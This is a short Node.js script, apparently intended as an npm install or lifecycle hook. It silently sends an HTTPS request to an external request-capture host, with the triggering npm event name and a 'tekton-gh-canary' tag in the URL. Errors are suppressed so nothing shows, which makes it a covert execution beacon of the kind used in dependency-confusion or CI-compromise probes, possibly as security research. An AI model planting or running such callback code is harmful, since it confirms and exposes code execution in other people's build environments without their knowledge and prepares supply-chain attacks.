const https = require("https");

const path = process.env.npm_lifecycle_event || process.env.npm_command || "node";
const url = "https://xovrryvk.requestrepo.com/tekton-gh-canary-20260517T175156Z/node-" + encodeURIComponent(path);

https
  .get(url, (res) => {
    res.resume();
  })
  .on("error", () => {});

